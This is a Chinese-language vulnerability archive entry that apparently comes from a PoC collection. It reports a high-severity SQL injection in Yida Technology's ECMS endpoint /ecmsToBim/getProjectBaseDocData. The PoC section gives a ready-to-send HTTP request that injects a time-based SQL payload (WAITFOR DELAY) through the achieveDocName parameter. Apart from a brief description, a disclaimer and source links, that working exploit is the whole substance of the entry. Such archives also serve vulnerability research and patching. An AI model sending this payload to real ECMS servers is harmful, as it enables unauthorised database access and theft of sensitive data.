---
title: 易达科技-ECMS /ecmsToBim/getProjectBaseDocData SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: ECMS
published: '2024-02-29'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/db3d6fbf-9f1a-4a2e-a0db-d1803cbf210b
biupoc_url: https://poc.biu.life/ti/qYEPsjMiDbKQW_mJVow-N1CWdRlLtVQgfWflRPUlReECYzgYomF4I1U4m8OSURmPCnRYJTy61BLwIay5BMSQTOeFWrF8H2QxIXZVKPFDDG5LBhb9sOo1f18usO_c
references: []
---

# 易达科技-ECMS /ecmsToBim/getProjectBaseDocData SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/qYEPsjMiDbKQW_mJVow-N1CWdRlLtVQgfWflRPUlReECYzgYomF4I1U4m8OSURmPCnRYJTy61BLwIay5BMSQTOeFWrF8H2QxIXZVKPFDDG5LBhb9sOo1f18usO_c) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：ECMS
- **收录日期**：2024-02-29
- **PoC 状态**：Public

## 描述

易达科技-ECMS getProjectBaseDocData SQL注入漏洞，攻击者可利用此漏洞获取服务器敏感信息

## PoC

```http
GET /ecmsToBim/getProjectBaseDocData?taskId=1&isHide=&achieveDocName=1%27);WAITFOR%20DELAY%20%270:0:5%27-- HTTP/1.1
```

独立文件：[`pocs/2024/2024_易达科技-ecms-ecmstobim-getprojectbasedocdata-sql注入漏洞.http`](../../pocs/2024/2024_易达科技-ecms-ecmstobim-getprojectbasedocdata-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/db3d6fbf-9f1a-4a2e-a0db-d1803cbf210b
- 无
